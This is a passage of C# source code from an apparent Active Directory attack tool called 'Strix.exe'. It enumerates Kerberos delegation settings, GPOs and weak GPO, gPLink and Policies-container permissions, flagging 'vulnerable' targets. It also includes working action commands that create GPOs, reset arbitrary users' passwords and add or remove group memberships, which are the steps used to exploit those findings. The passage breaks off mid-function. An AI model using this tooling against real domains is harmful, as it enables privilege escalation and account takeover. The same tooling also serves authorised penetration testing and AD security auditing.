                using (DirectorySearcher searcherCon = new DirectorySearcher())
                {
                    searcherCon.Filter = "(&(|(objectCategory=computer)(objectCategory=person))(msDS-AllowedToDelegateTo=*))";
                    searcherCon.PropertiesToLoad.Add("sAMAccountName");
                    searcherCon.PropertiesToLoad.Add("msDS-AllowedToDelegateTo");
                    searcherCon.PropertiesToLoad.Add("userAccountControl");

                    int conCount = 0;
                    foreach (SearchResult res in searcherCon.FindAll())
                    {
                        string name = res.Properties["sAMAccountName"].Count > 0 ? res.Properties["sAMAccountName"][0].ToString() : "N/A";
                        int uac = res.Properties["userAccountControl"].Count > 0 ? Convert.ToInt32(res.Properties["userAccountControl"][0]) : 0;

                        bool protocolTransition = (uac & 16777216) != 0;
                        string delegationType = protocolTransition ? "Constrained w/ Protocol Transition" : "Constrained (Kerberos Only)";

                        Console.WriteLine(String.Format("    [!] Alvo: {0} | Tipo: [{1}]", name, delegationType));

                        if (res.Properties["msDS-AllowedToDelegateTo"].Count > 0)
                        {
                            foreach (var targetSpn in res.Properties["msDS-AllowedToDelegateTo"])
                            {
                                Console.WriteLine(String.Format("        └── Delega para SPN: {0}", targetSpn.ToString()));
                            }
                        }
                        conCount++;
                    }
                    if (conCount == 0) PrintColored("    [+] Nenhuma delegacao restrita encontrada.", ConsoleColor.DarkGray);
                }

                // 3. Resource-Based Constrained Delegation (RBCD)
                PrintColored("\n[*] [3/3] Verificando Resource-Based Constrained Delegation (RBCD) e suas ACLs...", ConsoleColor.Cyan);
                using (DirectorySearcher searcherRbcd = new DirectorySearcher())
                {
                    searcherRbcd.Filter = "(&(objectCategory=computer)(msDS-AllowedToActOnBehalfOfOtherIdentity=*))";
                    searcherRbcd.PropertiesToLoad.Add("sAMAccountName");
                    searcherRbcd.PropertiesToLoad.Add("msDS-AllowedToActOnBehalfOfOtherIdentity");

                    int rbcdCount = 0;
                    foreach (SearchResult res in searcherRbcd.FindAll())
                    {
                        string targetName = res.Properties["sAMAccountName"].Count > 0 ? res.Properties["sAMAccountName"][0].ToString() : "N/A";
                        Console.WriteLine(String.Format("    [!] Recurso com RBCD Alvo: {0}", targetName));

                        try
                        {
                            if (res.Properties["msDS-AllowedToActOnBehalfOfOtherIdentity"].Count > 0)
                            {
                                byte[] secDescriptorBytes = (byte[])res.Properties["msDS-AllowedToActOnBehalfOfOtherIdentity"][0];
                                RawSecurityDescriptor rawSd = new RawSecurityDescriptor(secDescriptorBytes, 0);

                                if (rawSd.DiscretionaryAcl != null)
                                {
                                    foreach (CommonAce commonAce in rawSd.DiscretionaryAcl)
                                    {
                                        SecurityIdentifier accessorSid = commonAce.SecurityIdentifier;
                                        string accessorName = ResolveSidToName(accessorSid.Value);
                                        string accessorType = GetPrincipalType(accessorSid.Value);

                                        Console.WriteLine(String.Format("        └── Concedido para: {0} [{1}] ({2})",
                                            accessorName, accessorType, accessorSid.Value));
                                    }
                                }
                            }
                            else
                            {
                                Console.WriteLine("        [-] O atributo de delegacao esta vazio.");
                            }
                        }
                        catch (Exception exInner)
                        {
                            Console.WriteLine(String.Format("        [-] Erro ao parsear ACL do RBCD: {0}", exInner.Message));
                        }

                        rbcdCount++;
                    }
                    if (rbcdCount == 0) PrintColored("    [+] Nenhuma configuracao de RBCD encontrada.", ConsoleColor.DarkGray);
                }

                PrintColored("\n[*] Mapeamento avancado de delegacoes concluido.", ConsoleColor.DarkGray);
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao mapear delegacoes: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void FindGPOs()
        {
            PrintColored("[*] Enumerando todas as GPOs (Group Policy Objects) do dominio...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectClass=groupPolicyContainer)";
                    searcher.PropertiesToLoad.Add("displayName");
                    searcher.PropertiesToLoad.Add("name");
                    searcher.PropertiesToLoad.Add("gPCFileSysPath");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string displayName = result.Properties["displayName"].Count > 0 ? result.Properties["displayName"][0].ToString() : "N/A";
                        string name = result.Properties["name"].Count > 0 ? result.Properties["name"][0].ToString() : "N/A";
                        string syspath = result.Properties["gPCFileSysPath"].Count > 0 ? result.Properties["gPCFileSysPath"][0].ToString() : "N/A";

                        Console.WriteLine(String.Format("    [+] GPO: {0,-30} | GUID: {1}", displayName, name));
                        Console.WriteLine(String.Format("        └── Caminho SYSVOL: {0}", syspath));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de GPOs encontradas: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao enumerar GPOs: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        public static void FindWriteableGPOs()
        {
            PrintColored("[*] Analisando DACLs em GPOs em busca de permissões reais de escrita (ignorando CREATOR OWNER e Builtins)...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectClass=groupPolicyContainer)";
                    searcher.PropertiesToLoad.Add("displayName");
                    searcher.PropertiesToLoad.Add("name");
                    searcher.PageSize = 250;

                    int findings = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        try
                        {
                            string displayName = result.Properties["displayName"].Count > 0 ? result.Properties["displayName"][0].ToString() : "N/A";
                            string gpoGuid = result.Properties["name"].Count > 0 ? result.Properties["name"][0].ToString() : "N/A";

                            DirectoryEntry entry = result.GetDirectoryEntry();
                            AuthorizationRuleCollection rules = entry.ObjectSecurity.GetAccessRules(true, true, typeof(SecurityIdentifier));

                            foreach (AuthorizationRule rule in rules)
                            {
                                ActiveDirectoryAccessRule adRule = rule as ActiveDirectoryAccessRule;
                                if (adRule != null)
                                {
                                    if (adRule.IsInherited) continue;
                                    if (adRule.AccessControlType != AccessControlType.Allow) continue;

                                    string accessorSid = adRule.IdentityReference.Value;

                                    // Ignora contas padrão, Built-ins de alto privilégio e CREATOR OWNER (S-1-3-0)
                                    if (accessorSid == "S-1-3-0" ||
                                        accessorSid == "S-1-5-18" ||
                                        accessorSid == "S-1-5-32-544" ||
                                        accessorSid == "S-1-5-10" ||
                                        accessorSid.EndsWith("-512") ||
                                        accessorSid.EndsWith("-519") ||
                                        accessorSid.EndsWith("-518") ||
                                        accessorSid.EndsWith("-544"))
                                    {
                                        continue;
                                    }

                                    string rights = adRule.ActiveDirectoryRights.ToString();

                                    bool isWriteable = rights.Contains("GenericAll") ||
                                                       rights.Contains("WriteDacl") ||
                                                       rights.Contains("WriteOwner");

                                    if (isWriteable)
                                    {
                                        string accessorName = ResolveSidToName(accessorSid);
                                        Console.WriteLine(String.Format("    [!] GPO Vulneravel! Nome: {0} ({1})", displayName, gpoGuid));
                                        Console.WriteLine(String.Format("        └── Permissao: [{0}] concedida para: {1} ({2})", rights, accessorName, accessorSid));
                                        findings++;
                                    }
                                }
                            }
                        }
                        catch { }
                    }
                    PrintColored(String.Format("[*] Varredura de GPOs concluida. Total de GPOs vulneraveis reais: {0}", findings), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao varrer GPOs writeable: {0}", ex.Message), ConsoleColor.Red);
            }
        }

        private static string ResolveSidToName(string sidString)
        {
            try
            {
                SecurityIdentifier sid = new SecurityIdentifier(sidString);
                NTAccount account = (NTAccount)sid.Translate(typeof(NTAccount));
                return account.ToString();
            }
            catch
            {
                return sidString;
            }
        }

        private static string GetCurrentDomainSid()
        {
            try
            {
                using (DirectoryEntry rootDse = new DirectoryEntry("LDAP://RootDSE"))
                {
                    string defaultNamingContext = rootDse.Properties["defaultNamingContext"].Value.ToString();
                    using (DirectoryEntry domainEntry = new DirectoryEntry(String.Format("LDAP://{0}", defaultNamingContext)))
                    {
                        byte[] sidBytes = (byte[])domainEntry.Properties["objectSid"].Value;
                        SecurityIdentifier sid = new SecurityIdentifier(sidBytes, 0);
                        return sid.Value;
                    }
                }
            }
            catch
            {
                return "";
            }
        }

        private static string ResolveDnToSid(string distinguishedName)
        {
            try
            {
                using (DirectoryEntry entry = new DirectoryEntry(String.Format("LDAP://{0}", distinguishedName)))
                {
                    if (entry.Properties["objectSid"].Value != null)
                    {
                        byte[] sidBytes = (byte[])entry.Properties["objectSid"].Value;
                        SecurityIdentifier sid = new SecurityIdentifier(sidBytes, 0);
                        return sid.Value;
                    }
                }
            }
            catch { }
            return "";
        }

        public static void FindGPOLinks()
        {
            PrintColored("[*] Enumerando vinculos de GPO em Domain, Sites e OUs...", ConsoleColor.Yellow);

            try
            {
                string defaultNC;
                string configurationNC;
                GetGpoNamingContexts(out defaultNC, out configurationNC);

                Dictionary<string, string> gpoNames = GetGpoNameMap(defaultNC);
                int totalLinks = 0;

                EnumerateGpoScopes(defaultNC, configurationNC, delegate(SearchResult result, string scope)
                {
                    string gPLink = GetGpoProperty(result, "gPLink");
                    if (String.IsNullOrEmpty(gPLink))
                        return;

                    string dn = GetGpoProperty(result, "distinguishedName");
                    string scopeName = GetGpoProperty(result, "name");
                    if (String.IsNullOrEmpty(scopeName))
                        scopeName = dn;

                    int gPOptions = GetGpoIntProperty(result, "gPOptions");
                    bool blockInheritance = (gPOptions & 1) != 0;

                    MatchCollection matches = Regex.Matches(
                        gPLink,
                        @"\[LDAP://(.*?);(\d+)\]",
                        RegexOptions.IgnoreCase
                    );

                    if (matches.Count == 0)
                        return;

                    Console.WriteLine("\n[+] Escopo: " + scope);
                    Console.WriteLine("    Nome: " + scopeName);
                    Console.WriteLine("    DN: " + dn);

                    if (scope != "Site")
                        Console.WriteLine("    Block Inheritance: " + (blockInheritance ? "Yes" : "No"));

                    int linkOrder = 0;

                    foreach (Match match in matches)
                    {
                        linkOrder++;

                        string gpoDN = match.Groups[1].Value;
                        int options = Convert.ToInt32(match.Groups[2].Value);

                        bool disabled = (options & 1) != 0;
                        bool enforced = (options & 2) != 0;

                        string guid = ExtractGpoGuid(gpoDN);
                        string displayName = "Unknown GPO";

                        if (!String.IsNullOrEmpty(guid) && gpoNames.ContainsKey(guid))
                            displayName = gpoNames[guid];

                        Console.WriteLine("\n    GPO: " + displayName);
                        Console.WriteLine("    GUID: " + (guid ?? "Unknown"));
                        Console.WriteLine("    Link Order: " + linkOrder);
                        Console.WriteLine("    Link Status: " + (disabled ? "Disabled" : "Enabled"));
                        Console.WriteLine("    Enforced: " + (enforced ? "Yes" : "No"));
                        Console.WriteLine("    GPO DN: " + gpoDN);

                        totalLinks++;
                    }
                });

                PrintColored("[*] Total de vinculos encontrados: " + totalLinks, ConsoleColor.DarkGray);
                Console.WriteLine("[*] Nota: os vinculos sao feitos em Domain, Sites e OUs; nao diretamente em usuarios ou computadores.");
            }
            catch (Exception ex)
            {
                PrintColored("[-] Erro ao enumerar GPO Links: " + ex.Message, ConsoleColor.Red);
            }
        }

        private static bool HasAllRights(ActiveDirectoryRights actual, ActiveDirectoryRights requested)
        {
            return (actual & requested) == requested;
        }

        private static bool IsKnownAdministrativeSid(string sid)
        {
            if (String.IsNullOrEmpty(sid))
                return false;

            if (sid == "S-1-5-18" || sid == "S-1-5-19" || sid == "S-1-5-20" ||
                sid == "S-1-5-32-544" || sid == "S-1-5-32-548" ||
                sid == "S-1-5-32-549" || sid == "S-1-5-32-550" ||
                sid == "S-1-5-32-551")
                return true;

            string domainSid = GetCurrentDomainSid();
            if (!String.IsNullOrEmpty(domainSid) &&
                sid.StartsWith(domainSid + "-", StringComparison.OrdinalIgnoreCase))
            {
                string rid = sid.Substring(domainSid.Length + 1);
                return rid == "512" || rid == "516" || rid == "518" || rid == "519";
            }

            return false;
        }

        private static string EscapeSidForLdap(string sid)
        {
            SecurityIdentifier identifier = new SecurityIdentifier(sid);
            byte[] bytes = new byte[identifier.BinaryLength];
            identifier.GetBinaryForm(bytes, 0);

            System.Text.StringBuilder escaped = new System.Text.StringBuilder();
            foreach (byte value in bytes)
                escaped.Append("\\").Append(value.ToString("X2"));

            return escaped.ToString();
        }

        private static bool IsPrivilegedPrincipal(string sid)
        {
            if (IsKnownAdministrativeSid(sid))
                return true;

            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(objectSid=" + EscapeSidForLdap(sid) + ")";
                    searcher.SearchScope = SearchScope.Subtree;
                    searcher.PropertiesToLoad.Add("tokenGroups");

                    SearchResult result = searcher.FindOne();
                    if (result == null || result.Properties["tokenGroups"].Count == 0)
                        return false;

                    foreach (byte[] groupSidBytes in result.Properties["tokenGroups"])
                    {
                        string groupSid = new SecurityIdentifier(groupSidBytes, 0).Value;
                        if (IsKnownAdministrativeSid(groupSid))
                            return true;
                    }
                }
            }
            catch
            {

            }

            return false;
        }

        public static void FindGPLinkPermissions()
        {
            PrintColored("[*] Enumerando permissoes para vincular GPOs...", ConsoleColor.Yellow);

            try
            {
                string defaultNC;
                string configurationNC;
                GetGpoNamingContexts(out defaultNC, out configurationNC);

                int allowFindings = 0;
                int denyFindings = 0;

                EnumerateGpoScopes(defaultNC, configurationNC, delegate(SearchResult result, string scope)
                {
                    string dn = GetGpoProperty(result, "distinguishedName");
                    string name = GetGpoProperty(result, "name");

                    using (DirectoryEntry entry = result.GetDirectoryEntry())
                    {
                        try
                        {
                            AuthorizationRuleCollection rules = entry.ObjectSecurity.GetAccessRules(
                                true, true, typeof(SecurityIdentifier));

                            foreach (AuthorizationRule rule in rules)
                            {
                                ActiveDirectoryAccessRule ace = rule as ActiveDirectoryAccessRule;
                                if (ace == null)
                                    continue;

                                string sid = ace.IdentityReference.Value;

                                if (sid == "S-1-3-0" || sid == "S-1-5-10" || IsPrivilegedPrincipal(sid))
                                    continue;

                                ActiveDirectoryRights rights = ace.ActiveDirectoryRights;

                                bool genericAll = HasAllRights(rights, ActiveDirectoryRights.GenericAll);
                                bool genericWrite = HasAllRights(rights, ActiveDirectoryRights.GenericWrite);
                                bool writeProperty = HasAllRights(rights, ActiveDirectoryRights.WriteProperty);
                                bool writeDacl = HasAllRights(rights, ActiveDirectoryRights.WriteDacl);
                                bool writeOwner = HasAllRights(rights, ActiveDirectoryRights.WriteOwner);

                                bool propertyAppliesToGplink =
                                    ace.ObjectType == Guid.Empty || ace.ObjectType == GpoLinkAttributeGuid;

                                bool directWrite = genericAll || genericWrite ||
                                    (writeProperty && propertyAppliesToGplink);

                                bool aclControl = writeDacl || writeOwner;

                                if (!directWrite && !aclControl)
                                    continue;

                                string principal = ResolveSidToName(sid);
                                if (principal.EndsWith("\\Organization Management", StringComparison.OrdinalIgnoreCase) ||
                                    principal.EndsWith("\\Exchange Trusted Subsystem", StringComparison.OrdinalIgnoreCase) ||
                                    principal.EndsWith("\\Exchange Windows Permissions", StringComparison.OrdinalIgnoreCase) || 
                                    principal.EndsWith("\\Exchange Servers", StringComparison.OrdinalIgnoreCase))
                                    continue;
                                string category = "";

                                if (directWrite)
                                    category = "Direct GPLink modification";

                                if (aclControl)
                                    category += (category.Length > 0 ? " + " : "") + "ACL/Owner control";

                                Console.WriteLine();
                                Console.WriteLine("    [{0}] {1}",
                                    ace.AccessControlType == AccessControlType.Allow ? "!" : "-", category);
                                Console.WriteLine("        Principal: {0}", principal);
                                Console.WriteLine("        SID: {0}", sid);
                                Console.WriteLine("        Scope: {0}", scope);
                                Console.WriteLine("        Object: {0}", name);
                                Console.WriteLine("        DN: {0}", dn);
                                Console.WriteLine("        Rights: {0}", rights);
                                Console.WriteLine("        ObjectType: {0}", ace.ObjectType);
                                Console.WriteLine("        Inherited: {0}", ace.IsInherited ? "Yes" : "No");

                                if (ace.AccessControlType == AccessControlType.Deny)
                                {
                                    Console.WriteLine("        [!] Deny ACE: avaliar junto das demais ACEs para determinar acesso efetivo.");
                                    denyFindings++;
                                }
                                else
                                {
                                    if (directWrite)
                                        Console.WriteLine("        [!] Pode alterar diretamente o atributo gPLink.");
                                    if (aclControl)
                                        Console.WriteLine("        [!] Controle indireto: pode modificar a DACL ou o Owner do escopo.");
                                    allowFindings++;
                                }
                            }
                        }
                        catch (Exception exInner)
                        {
                            Console.WriteLine("    [-] Nao foi possivel ler a DACL de " + dn + ": " + exInner.Message);
                        }
                    }
                });

                PrintColored(String.Format(
                    "[*] ACEs Allow relevantes: {0} | ACEs Deny relevantes: {1}",
                    allowFindings, denyFindings), ConsoleColor.DarkGray);
            }
            catch (Exception ex)
            {
                PrintColored("[-] Erro ao enumerar permissoes de GPO Link: " + ex.Message, ConsoleColor.Red);
            }
        }

        public static void FindGPOCreators()
        {
            PrintColored("[*] Enumerando permissoes para criar GPOs...", ConsoleColor.Yellow);

            try
            {
                string defaultNC;
                string configurationNC;
                GetGpoNamingContexts(out defaultNC, out configurationNC);

                string policiesDN = "CN=Policies,CN=System," + defaultNC;

                Guid gpoClassGuid = GpoContainerClassGuid;

                int allowFindings = 0;
                int denyFindings = 0;

                using (DirectoryEntry entry = new DirectoryEntry("LDAP://" + policiesDN))
                {
                    AuthorizationRuleCollection rules = entry.ObjectSecurity.GetAccessRules(
                        true,
                        true,
                        typeof(SecurityIdentifier));

                    foreach (AuthorizationRule rule in rules)
                    {
                        ActiveDirectoryAccessRule ace = rule as ActiveDirectoryAccessRule;

                        if (ace == null)
                            continue;

                        string sid = ace.IdentityReference.Value;
                        ActiveDirectoryRights rights = ace.ActiveDirectoryRights;

                        bool createChild = HasAllRights(
                            rights,
                            ActiveDirectoryRights.CreateChild);

                        bool genericAll = HasAllRights(
                            rights,
                            ActiveDirectoryRights.GenericAll);

                        bool writeDacl = HasAllRights(
                            rights,
                            ActiveDirectoryRights.WriteDacl);

                        bool writeOwner = HasAllRights(
                            rights,
                            ActiveDirectoryRights.WriteOwner);

                        bool appliesToAllClasses = ace.ObjectType == Guid.Empty;
                        bool appliesToGpoClass = ace.ObjectType == gpoClassGuid;

                        bool canCreateGpo = createChild &&
                            (appliesToAllClasses || appliesToGpoClass);

                        bool canControlContainer = genericAll &&
                            appliesToAllClasses;

                        bool canModifyDacl = writeDacl &&
                            appliesToAllClasses;

                        bool canModifyOwner = writeOwner &&
                            appliesToAllClasses;

                        bool indirectControl = canModifyDacl || canModifyOwner;

                        if (!canCreateGpo &&
                            !canControlContainer &&
                            !indirectControl)
                        {
                            continue;
                        }

                        string principal = ResolveSidToName(sid);

                        Console.WriteLine();

                        Console.WriteLine(
                            "    [{0}] Permissao relevante no container de GPO",
                            ace.AccessControlType == AccessControlType.Allow ? "!" : "-");

                        PrintColored("        Principal: " + principal, GetPrincipalColor(sid));
                        Console.WriteLine("        SID: {0}", sid);
                        Console.WriteLine("        Container: CN=Policies,CN=System");
                        Console.WriteLine("        DN: {0}", policiesDN);
                        Console.WriteLine("        Rights: {0}", rights);
                        Console.WriteLine("        ObjectType: {0}", ace.ObjectType);
                        Console.WriteLine("        Inherited: {0}", ace.IsInherited ? "Yes" : "No");

                        if (canCreateGpo)
                        {
                            Console.WriteLine("        Capability: Can Create GPO");

                            if (appliesToAllClasses)
                            {
                                Console.WriteLine(
                                    "        Scope: CreateChild applies to all child object classes");
                            }
                            else
                            {
                                Console.WriteLine(
                                    "        Scope: CreateChild applies specifically to groupPolicyContainer");
                            }
                        }

                        if (canControlContainer)
                        {
                            Console.WriteLine(
                                "        Capability: GenericAll - Full Control on the Policies container");

                            Console.WriteLine(
                                "        [!] This broad permission includes the ability to create GPO child objects.");
                        }

                        if (canModifyDacl)
                        {
                            Console.WriteLine(
                                "        Capability: WriteDacl - Can modify the container DACL");

                            Console.WriteLine(
                                "        [!] Indirect path: may allow granting CreateChild to another principal.");
                        }

                        if (canModifyOwner)
                        {
                            Console.WriteLine(
                                "        Capability: WriteOwner - Can take ownership of the container");

                            Console.WriteLine(
                                "        [!] Indirect path: ownership may allow subsequent DACL modification.");
                        }

                        if (ace.AccessControlType == AccessControlType.Deny)
                        {
                            Console.WriteLine(
                                "        [!] Deny ACE: avaliar junto das demais ACEs e do token do usuario.");

                            denyFindings++;
                        }
                        else
                        {
                            if (canCreateGpo || canControlContainer)
                            {
                                Console.WriteLine(
                                    "        [!] Permissao Allow relacionada a criacao de GPO identificada.");
                            }

                            if (indirectControl)
                            {
                                Console.WriteLine(
                                    "        [!] Controle indireto identificado; nao confirma criacao direta de GPO.");
                            }

                            allowFindings++;
                        }
                    }
                }

                PrintColored(
                    String.Format(
                        "[*] ACEs Allow relevantes: {0} | ACEs Deny relevantes: {1}",
                        allowFindings,
                        denyFindings),
                    ConsoleColor.DarkGray);

                Console.WriteLine(
                    "[*] Nota: a enumeracao identifica ACEs individuais; nao calcula o acesso efetivo combinando grupos, token e precedencia de Deny.");
            }
            catch (Exception ex)
            {
                PrintColored(
                    "[-] Erro ao enumerar criadores de GPO: " + ex.Message,
                    ConsoleColor.Red);
            }
        }

        private static readonly Guid GpoLinkAttributeGuid =
            new Guid("f30e3bbe-9ff0-11d1-b603-0000f80367c1");

        private static readonly Guid GpoContainerClassGuid =
            new Guid("f30e3bc2-9ff0-11d1-b603-0000f80367c1");

        private static void GetGpoNamingContexts(out string defaultNC, out string configurationNC)
        {
            using (DirectoryEntry rootDse = new DirectoryEntry("LDAP://RootDSE"))
            {
                defaultNC = rootDse.Properties["defaultNamingContext"].Value.ToString();
                configurationNC = rootDse.Properties["configurationNamingContext"].Value.ToString();
            }
        }

        private static Dictionary<string, string> GetGpoNameMap(string defaultNC)
        {
            Dictionary<string, string> names =
                new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);

            string policiesDN = "CN=Policies,CN=System," + defaultNC;

            using (DirectoryEntry root = new DirectoryEntry("LDAP://" + policiesDN))
            using (DirectorySearcher searcher = new DirectorySearcher(root))
            {
                searcher.Filter = "(objectClass=groupPolicyContainer)";
                searcher.SearchScope = SearchScope.Subtree;
                searcher.PageSize = 500;
                searcher.PropertiesToLoad.Add("name");
                searcher.PropertiesToLoad.Add("displayName");

                using (SearchResultCollection results = searcher.FindAll())
                {
                    foreach (SearchResult result in results)
                    {
                        string guid = GetGpoProperty(result, "name").Trim('{', '}');
                        string displayName = GetGpoProperty(result, "displayName");

                        if (!String.IsNullOrEmpty(guid))
                            names[guid] = String.IsNullOrEmpty(displayName) ? guid : displayName;
                    }
                }
            }

            return names;
        }
        private static ConsoleColor GetPrincipalColor(string sid)
        {
            if (sid == "S-1-5-18" ||
                sid == "S-1-5-19" ||
                sid == "S-1-5-20" ||
                sid.StartsWith("S-1-5-32-"))
                return ConsoleColor.DarkGray;

            string[] privilegedRids = { "-512", "-516", "-518", "-519", "-520" };

            foreach (string rid in privilegedRids)
            {
                if (sid.EndsWith(rid, StringComparison.OrdinalIgnoreCase))
                    return ConsoleColor.Yellow;
            }

            try
            {
                using (DirectoryEntry objectEntry = new DirectoryEntry("LDAP://<SID=" + sid + ">"))
                {
                    string objectClass = objectEntry.SchemaClassName;

                    if (String.Equals(objectClass, "user", StringComparison.OrdinalIgnoreCase))
                        return ConsoleColor.Red;

                    if (String.Equals(objectClass, "group", StringComparison.OrdinalIgnoreCase))
                        return ConsoleColor.Cyan;
                }
            }
            catch
            {
            }

            return ConsoleColor.Gray;
        }

        
        private static void EnumerateGpoScopes(
            string defaultNC,
            string configurationNC,
            Action<SearchResult, string> callback)
        {
            using (DirectoryEntry root = new DirectoryEntry("LDAP://" + defaultNC))
            using (DirectorySearcher searcher = new DirectorySearcher(root))
            {
                searcher.Filter = "(objectCategory=domainDNS)";
                searcher.SearchScope = SearchScope.Base;
                searcher.PageSize = 500;
                AddGpoScopeProperties(searcher);

                using (SearchResultCollection results = searcher.FindAll())
                {
                    foreach (SearchResult result in results)
                        callback(result, "Domain");
                }
            }

            string sitesDN = "CN=Sites," + configurationNC;

            using (DirectoryEntry root = new DirectoryEntry("LDAP://" + sitesDN))
            using (DirectorySearcher searcher = new DirectorySearcher(root))
            {
                searcher.Filter = "(objectCategory=site)";
                searcher.SearchScope = SearchScope.Subtree;
                searcher.PageSize = 500;
                AddGpoScopeProperties(searcher);

                using (SearchResultCollection results = searcher.FindAll())
                {
                    foreach (SearchResult result in results)
                        callback(result, "Site");
                }
            }

            using (DirectoryEntry root = new DirectoryEntry("LDAP://" + defaultNC))
            using (DirectorySearcher searcher = new DirectorySearcher(root))
            {
                searcher.Filter = "(objectCategory=organizationalUnit)";
                searcher.SearchScope = SearchScope.Subtree;
                searcher.PageSize = 500;
                AddGpoScopeProperties(searcher);

                using (SearchResultCollection results = searcher.FindAll())
                {
                    foreach (SearchResult result in results)
                        callback(result, "OU");
                }
            }
        }

        private static void AddGpoScopeProperties(DirectorySearcher searcher)
        {
            searcher.PropertiesToLoad.Add("distinguishedName");
            searcher.PropertiesToLoad.Add("name");
            searcher.PropertiesToLoad.Add("gPLink");
            searcher.PropertiesToLoad.Add("gPOptions");
        }

        private static string GetGpoProperty(SearchResult result, string property)
        {
            if (!result.Properties.Contains(property) || result.Properties[property].Count == 0)
                return "";

            return result.Properties[property][0].ToString();
        }

        private static int GetGpoIntProperty(SearchResult result, string property)
        {
            int value;
            return Int32.TryParse(GetGpoProperty(result, property), out value) ? value : 0;
        }

        private static string ExtractGpoGuid(string dn)
        {
            Match match = Regex.Match(
                dn,
                @"\{?([0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})\}?"
            );

            return match.Success ? match.Groups[1].Value : null;
        }


        public static void CreateGPO(string[] args)
        {
            if (args.Length < 2 || args.Length > 3)
            {
                PrintColored("[-] Uso: Strix.exe gpocreate <NomeDaGPO> [Dominio.local]", ConsoleColor.Red);
                return;
            }

            string gpoName = args[1].Trim();
            string domain = args.Length == 3 ? args[2].Trim() : null;

            if (String.IsNullOrWhiteSpace(gpoName))
            {
                PrintColored("[-] Informe um nome valido para a GPO.", ConsoleColor.Red);
                return;
            }

            try
            {
                string defaultNC;
                string configurationNC;
                string server;

                GetGpoDirectoryContext(domain, out defaultNC, out configurationNC, out server);

                string script =
                    "$ErrorActionPreference = 'Stop'; " +
                    "try { " +
                    "Import-Module GroupPolicy -ErrorAction Stop; " +
                    "$gpo = New-GPO -Name " + EscapePowerShellString(gpoName) +
                    " -Domain " + EscapePowerShellString(domain ?? GetDomainFromNamingContext(defaultNC)) +
                    " -Server " + EscapePowerShellString(server) +
                    " -ErrorAction Stop; " +
                    "$gpo | Select-Object DisplayName, Id, GpoStatus | ConvertTo-Json -Compress; " +
                    "exit 0; " +
                    "} catch { " +
                    "[Console]::Error.WriteLine($_.Exception.Message); " +
                    "exit 1; " +
                    "}";

                PrintColored("[*] Criando GPO no dominio...", ConsoleColor.Yellow);
                Console.WriteLine("    Nome: " + gpoName);
                Console.WriteLine("    Dominio: " + GetDomainFromNamingContext(defaultNC));
                Console.WriteLine("    Domain Controller: " + server);

                string output;
                string error;

                bool success = ExecuteGroupPolicyPowerShell(script, out output, out error);

                if (!success)
                {
                    PrintColored("[-] Falha ao criar GPO.", ConsoleColor.Red);

                    if (!String.IsNullOrWhiteSpace(error))
                        Console.WriteLine("    Erro: " + error);

                    return;
                }

                PrintColored("[+] GPO criada com sucesso!", ConsoleColor.Green);
                Console.WriteLine();
                Console.WriteLine("    Resultado:");
                Console.WriteLine("    " + output);
            }
            catch (Exception ex)
            {
                PrintColored("[-] Erro ao criar GPO: " + ex.Message, ConsoleColor.Red);
            }
        }

        public static void SetNewPassword(string[] args)
        {
            if (args.Length < 3)
            {
                Console.WriteLine(
                    "Usage: Strix.exe setpassword <Usuário> <Nova Senha>"
                );
                return;
            }

            string identity = args[1];
            string newPassword = args[2];

            try
            {
                using (WindowsIdentity currentIdentity =
                       WindowsIdentity.GetCurrent())
                {
                    Console.WriteLine(
                        "[*] Current identity: " + currentIdentity.Name
                    );

                    Console.WriteLine(
                        "[*] Authentication: " + currentIdentity.IsAuthenticated
                    );
                }

                using (PrincipalContext context =
                       new PrincipalContext(ContextType.Domain))
                {
                    using (UserPrincipal user =
                           UserPrincipal.FindByIdentity(context, identity))
                    {
                        if (user == null)
                        {
                            Console.WriteLine(
                                "[!] User '" + identity + "' not found."
                            );
                            return;
                        }

                        Console.WriteLine(
                            "[*] Target: " + user.SamAccountName
                        );

                        user.SetPassword(newPassword);
                        user.Save();

                        Console.WriteLine(
                            "[+] Password successfully reset."
                        );
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                Console.WriteLine(
                    "[!] Insufficient permissions."
                );
            }
            catch (PrincipalOperationException ex)
            {
                Console.WriteLine(
                    "[!] Active Directory error: " + ex.Message
                );
            }
            catch (Exception ex)
            {
                Console.WriteLine(
                    "[!] Error: " + ex.Message
                );
            }
        }

        public static void AddUserToGroup(string[] args)
        {
            if (args.Length < 3)
            {
                Console.WriteLine("Uso: Strix.exe addusergroup <usuario> <grupo>");
                return;
            }

            Console.WriteLine("[*] Verificando associação do usuário ao grupo...");

            CheckUserGroup(args[1], args[2], true);
        }

        public static void RemoveUserFromGroup(string[] args)
        {
            if (args.Length < 3)
            {
                Console.WriteLine("Uso: Strix.exe removeusergroup <usuario> <grupo>");
                return;
            }

            Console.WriteLine("[*] Verificando associação do usuário ao grupo...");

            CheckUserGroup(args[1], args[2], false);
        }

        public static void CheckUserGroup(
            string username,
            string groupName,
            bool adding)
        {
            try
            {
                using (PrincipalContext context =
                    new PrincipalContext(ContextType.Domain))
                {
                    using (UserPrincipal user =
                        UserPrincipal.FindByIdentity(context, username))
                    {
                        if (user == null)
                        {
                            Console.WriteLine("[-] Usuário não encontrado: " + username);
                            return;
                        }

                        using (GroupPrincipal group =
                            GroupPrincipal.FindByIdentity(context, groupName))
                        {
                            if (group == null)
                            {
                                Console.WriteLine("[-] Grupo não encontrado: " + groupName);
                                return;
                            }

                            bool isMember = group.Members.Contains(user);

